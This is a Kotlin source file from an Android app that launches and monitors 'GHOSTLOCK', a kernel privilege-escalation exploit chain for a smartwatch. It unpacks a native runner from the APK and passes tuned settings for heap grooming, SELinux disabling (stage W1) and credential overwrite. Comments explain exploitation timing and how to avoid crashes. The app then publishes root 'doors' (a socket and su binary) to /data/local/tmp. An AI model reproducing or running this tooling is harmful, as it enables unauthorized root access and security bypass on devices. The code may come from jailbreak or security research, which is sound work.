package com.stevezmt.glwear

import android.content.Context
import android.os.Handler
import android.os.Looper
import androidx.compose.runtime.getValue
import androidx.compose.runtime.mutableStateListOf
import androidx.compose.runtime.mutableStateOf
import androidx.compose.runtime.setValue
import androidx.compose.runtime.snapshots.SnapshotStateList
import java.io.File
import java.io.RandomAccessFile

/**
 * Everything the UI observes, plus the child-process plumbing.
 *
 * This lives in a process-wide singleton rather than in the Activity: the log
 * has to survive the Activity being recreated, and `am start --es mode w1` (the
 * adb entry point used for testing) must not restart a run that is already in
 * progress.
 */
object GlRunner {

    /** Text shown above the log. */
    var status by mutableStateOf("idle")
        private set

    /** True while a child is alive; the buttons are disabled then. */
    var running by mutableStateOf(false)
        private set

    /** Every line the runner printed, oldest first. */
    val lines: SnapshotStateList<String> = mutableStateListOf()

    /** Ring buffer size.  4000 monospace lines is ~40 runs of output. */
    private const val MAX_LINES = 4000

    /** The run's output file, inside the DE files dir. */
    const val LAST_LOG = "run.out"

    private val main = Handler(Looper.getMainLooper())
    private var proc: Process? = null

    const val ASSET_NAME = "gl"
    const val RUNNER_NAME = "gl"

    private fun emit(line: String) {
        main.post {
            lines.add(line)
            val over = lines.size - MAX_LINES
            if (over > 0) lines.removeRange(0, over)
        }
        android.util.Log.d("GLW", line)
    }

    fun clear() = main.post { lines.clear() }

    /**
     * Put the tail of the previous run on screen.  Called when the Activity
     * comes up with an empty in-memory log, which is what happens after a kernel
     * panic, after system_server restarts and takes this process with it, or
     * after the app is simply relaunched.
     */
    fun restoreLastLog(ctx: Context) {
        if (lines.isNotEmpty()) return
        try {
            val dir = ctx.createDeviceProtectedStorageContext().filesDir ?: return
            val f = File(dir, LAST_LOG)
            if (!f.exists()) return
            val tail = f.readText().lines().takeLast(400)
            main.post {
                lines.add("=== previous run (${f.length()} bytes, last ${tail.size} lines) ===")
                tail.forEach { lines.add(it) }
            }
        } catch (_: Throwable) {
        }
    }

    /** `mode=dump`: echo the persisted run log to logcat, for the host side. */
    private fun dump(ctx: Context) {
        val dir = ctx.createDeviceProtectedStorageContext().filesDir
        val f = if (dir != null) File(dir, LAST_LOG) else null
        val text = if (f != null && f.exists()) f.readText() else "(no $LAST_LOG)"
        val tail = text.lines().takeLast(800)
        status = "dump: ${tail.size} lines"
        tail.forEach { if (it.isNotEmpty()) android.util.Log.d("GLW", it) }
    }

    /** Env used by every run; kept in one place so adb and the buttons agree. */
    private fun envFor(forceW1: Boolean, settle: Boolean, settleMaxMs: String,
                       settleMinMs: String): Map<String, String> = mapOf(
        // Wait for the machine to settle before touching anything (see
        // settle_gate() in util.c).  While the watch is unlocked it allocates
        // thousands of pages a second and that churn is what takes the
        // reclaimed page away: at AFU the prepare lands and the walk then reads
        // a page that is no longer ours.  This is the iOS-jailbreak shape:
        // unlock, wait for the device to go quiet, then strike.
        "GHOSTLOCK_SETTLE" to if (settle) "1" else "0",
        "GHOSTLOCK_SETTLE_MAXMS" to settleMaxMs,
        "GHOSTLOCK_SETTLE_MINMS" to settleMinMs,
        "GHOSTLOCK_SETTLE_QUIET" to "3",
        "GHOSTLOCK_SETTLE_WINDOW" to "5000",
        "GHOSTLOCK_TASK_LEAK" to "1",
        // 3, not 1: a prepare attempt can now fail *safely* (the mm_struct leak
        // guard rejects a false KernelSnitch collision instead of letting the
        // walk fault on an unmapped direct-map address -- see
        // apply_iomem_cache()), so retrying in-process is strictly better than
        // ending the run and needing another launch.
        "GHOSTLOCK_MAX_ATTEMPTS" to "3",
        "GHOSTLOCK_W2_SECOND" to "realcred",
        "GHOSTLOCK_FLUSH" to "1",
        // Reclaim breadth.  presteal_pool(0) releases ~1040 order-2 blocks one
        // instruction before the target free, so the reclaim has to be able to
        // sweep past all of them: 48 pairs == ~1248 frag pages.  (The binary
        // defaults to 48 as well; stated here so the app pins the value that
        // was measured to work at AFU.)
        "GHOSTLOCK_PAIRS" to "48",
        "GHOSTLOCK_CHILD_EXIT_SECS" to "45",
        // The binary only colours a real terminal; say it explicitly too.  (The
        // old UI showed the raw bytes: "[33m[*]" and friends.)
        "GHOSTLOCK_NO_COLOR" to "1",
        // Run W1 even when SELinux already reads permissive.  Without it the
        // stage prints "SELinux already permissive" and returns, which on an
        // already-exploited dev boot looks exactly like "W1 is broken in the
        // untrusted_app domain" -- it was simply never attempted.
        "GHOSTLOCK_FORCE_W1" to if (forceW1) "1" else "0",
        // Owner pool.  Only one walk may use a given owner task: a walk rewrites
        // that task's PI tree, and the next walk reusing it dies at
        // rt_mutex_adjust_prio_chain+0xfa8.  In this domain perf_event_open is
        // denied until W1 has turned the policy off, so before W1 nothing can be
        // leaked, W1 falls back to init_task -- and that is exactly how the chain
        // died here (crash pc = +0xfa8, 2026-09-30).  The binary builds the pool
        // right before W2, when the leak works again; ask for enough tasks that
        // W2's two walks and W3's one each get an untouched owner.
        "GHOSTLOCK_OWNER_POOL" to "1",
        "GHOSTLOCK_LEAKS" to "6",
    )

    private fun argsFor(mode: String): List<String> = when (mode) {
        "dry" -> listOf("--dry-run")
        // Which syscalls are reachable from a real untrusted_app process:
        // classifies each as EPERM (allowed by the filter, refused on creds)
        // vs SIGSYS (the filter traps it).  Zero kernel writes.
        "seccomp" -> listOf("--seccomp-probe")
        "spray" -> listOf("--spray-only")
        "w1" -> listOf("--w1-only")
        "help" -> listOf("--help")
        else -> emptyList()          // "full"
    }

    /**
     * Unpack the runner out of the APK into the app's own data dir.
     *
     * assets + filesDir, not jniLibs/nativeLibraryDir: the watch runs a 32-bit
     * userspace (ro.product.cpu.abilist = armeabi-v7a,armeabi) so an arm64-only
     * APK is rejected by the installer, and the primitive needs a 64-bit
     * process.  filesDir is executable because this app is targetSdk 27
     * (untrusted_app_27 keeps app_data_file:file execute).
     */
    private fun unpack(ctx: Context, dir: File): File? {
        val out = File(dir, RUNNER_NAME)
        return try {
            // assets.open().available() is not an asset size -- count the bytes.
            val assetSize = ctx.assets.open(ASSET_NAME).use { inp ->
                var n = 0L
                val b = ByteArray(64 * 1024)
                while (true) {
                    val r = inp.read(b)
                    if (r <= 0) break
                    n += r
                }
                n
            }
            if (!out.exists() || out.length() != assetSize) {
                ctx.assets.open(ASSET_NAME).use { inp ->
                    java.io.FileOutputStream(out).use { o -> inp.copyTo(o) }
                }
            }
            out.setExecutable(true, false)
            if (!out.canExecute()) {
                emit("!! ${out.absolutePath} not executable (selinux?)")
                null
            } else {
                emit("runner ${out.absolutePath} ($assetSize bytes)")
                out
            }
        } catch (t: Throwable) {
            emit("unpack failed: $t")
            null
        }
    }

    /** Mode names are the same ones `am start --es mode X` accepts. */
    fun start(
        ctx: Context,
        mode: String,
        forceW1: Boolean = false,
        settle: Boolean = mode == "full" || mode == "w1",
        settleMaxMs: String = "600000",
        settleMinMs: String? = null,      // null = decide from the lock state
    ) {
        // Device-protected storage: the run has to work at BFU, where CE is
        // unavailable and SELinux is still enforcing.
        val dp = ctx.createDeviceProtectedStorageContext()
        val dir = dp.filesDir ?: ctx.filesDir

        if (mode == "dump") {
            dump(dp)
            return
        }
        if (running) {
            emit("-- busy, ignoring '$mode'")
            status = "busy ($mode ignored)"
            return
        }
        val logFile = File(dir, LAST_LOG)
        try {
            logFile.delete()
        } catch (_: Throwable) {
        }
        val bin = unpack(dp, dir) ?: run { status = "$mode: no runner"; return }

        val args = argsFor(mode)
        // At BFU there is nothing to settle and this path is the reliable one,
        // so only wait the extra minutes when the user is actually present.
        //
        // NOT KeyguardManager.isDeviceLocked: on a watch the screen is almost
        // always off, and that reports "locked" even after the user has
        // unlocked -- measured 2026-09-30, which is why the gate fired after 15 s
        // instead of waiting.  UserManager.isUserUnlocked() is the BFU/AFU
        // distinction proper and does not care about the screen.
        val um = ctx.getSystemService(android.content.Context.USER_SERVICE)
                as android.os.UserManager
        val userUnlocked = try { um.isUserUnlocked } catch (_: Throwable) { false }
        val settleMin = settleMinMs ?: if (userUnlocked) "300000" else "0"
        emit(
            "--- $mode  args=${args.joinToString(" ")}  home=${dir.absolutePath}" +
                "  settle=$settle min=${settleMin}ms max=${settleMaxMs}ms" +
                " userUnlocked=$userUnlocked"
        )

        val pb = ProcessBuilder(listOf(bin.absolutePath) + args)
            .directory(dir)
            .redirectErrorStream(true)
            // Straight into a file, NOT through a pipe into this process.
            // Measured: while the chain is inside W2, system_server dies
            // ("AssertionError: cork underflow: cache_key.package_info",
            // PropertyInvalidatedCache.java:1183) and the framework takes the app
            // processes down with it.  With a pipe the child then runs blind and
            // its whole log is lost -- two chain attempts produced 1 and 103
            // lines and no explanation at all.  A file decouples the two: the
            // child keeps writing, and `mode=dump` reads it back afterwards.
            .redirectOutput(ProcessBuilder.Redirect.appendTo(logFile))
        val env = pb.environment()
        env["GHOSTLOCK_HOME"] = dir.absolutePath
        // What the exploit roots is only reachable by this uid, so also stage
        // the doors where adb shell can use them.
        env["GHOSTLOCK_PUBLISH_DIR"] = "/data/local/tmp"
        envFor(forceW1, settle, settleMaxMs, settleMin).forEach { (k, v) ->
            env[k] = v
        }

        status = "running: $mode"
        running = true
        // Foreground service BEFORE the child starts: at BFU the UI is not
        // visible, so a cached process is reaped within about a second.
        ExploitService.start(ctx)
        val p = try {
            pb.start()
        } catch (t: Throwable) {
            emit("spawn failed: $t")
            status = "$mode: spawn failed"
            running = false
            return
        }
        proc = p

        Thread { tailOutput(ctx, p, logFile, dir, mode) }.start()
    }

    /**
     * Follow the run's output file and mirror it into the UI.
     *
     * Deliberately file-based rather than a pipe: see the comment on
     * redirectOutput above.  It also means the UI can simply re-read whatever
     * the child managed to write, even if this process was killed and restarted
     * in the middle of the run (which is what `mode=dump` is for).
     */
    private fun tailOutput(ctx: Context, p: Process, logFile: File, dir: File, mode: String) {
        var pos = 0L
        var pending = ""
        var quietTicks = 0

        fun drain() {
            val len = try { logFile.length() } catch (_: Throwable) { return }
            if (len <= pos) return
            try {
                RandomAccessFile(logFile, "r").use { raf ->
                    raf.seek(pos)
                    val want = (len - pos).coerceAtMost(1L shl 20).toInt()
                    val buf = ByteArray(want)
                    val got = raf.read(buf)
                    if (got > 0) {
                        pos += got
                        quietTicks = 0
                        pending += String(buf, 0, got)
                        val cut = pending.lastIndexOf('\n')
                        if (cut >= 0) {
                            pending.substring(0, cut).split('\n').forEach {
                                if (it.isNotEmpty()) {
                                    emit(stripAnsi(it.substringAfterLast('\r')))
                                }
                            }
                            pending = pending.substring(cut + 1)
                        }
                    }
                }
            } catch (_: Throwable) {
            }
        }

        while (true) {
            drain()
            val alive = try { p.isAlive } catch (_: Throwable) { false }
            // Count quiet ticks even while the child lives: a successful chain
            // leaves the runner PARKED on purpose (it holds the page and the
            // route threads), so `isAlive` stays true forever and the buttons
            // would stay greyed out with the log already complete.  A parked
            // process that has printed nothing for 30 s means the run is over.
            quietTicks++
            if (quietTicks > if (alive) 150 else 300) break   // 30 s / 60 s
            Thread.sleep(200)
        }
        drain()
        if (pending.isNotEmpty()) emit(stripAnsi(pending.substringAfterLast('\r')))

        val rc = try { p.exitValue() } catch (_: Throwable) { -1 }
        main.post {
            running = false
            proc = null
            ExploitService.stop(ctx)
            status = if (rc == 0) "$mode done (runner may stay parked)" else "$mode rc=$rc"
            val summary = "--- exit rc=$rc  doors: " +
                "sock=${File(dir, "glroot.sock").exists()} " +
                "su=${File(dir, "su").exists()} " +
                "info=${File(dir, "glroot.info").exists()} " +
                "published=${File("/data/local/tmp", "glroot.sock").exists()}"
            lines.add(summary)
            android.util.Log.d("GLW", summary)
        }
    }

    /**
     * Remove ANSI escape sequences.
     *
     * The runner colours its output for terminals; the old TextView showed the
     * raw bytes.  This handles CSI (ESC [ ... final-byte) and two-character
     * escapes, and drops remaining C0 control characters.
     */
    private fun stripAnsi(s: String): String {
        if (s.indexOf('\u001b') < 0 && s.none { it.code < 0x20 && it != '\t' }) return s
        val out = StringBuilder(s.length)
        var i = 0
        while (i < s.length) {
            val c = s[i]
            if (c == '\u001b') {
                i++
                if (i < s.length && s[i] == '[') {
                    i++
                    while (i < s.length && s[i] !in '@'..'~') i++
                    if (i < s.length) i++
                } else if (i < s.length) {
                    i++
                }
            } else if (c.code < 0x20 && c != '\t') {
                i++
            } else {
                out.append(c)
                i++
            }
        }
        return out.toString()
    }
}
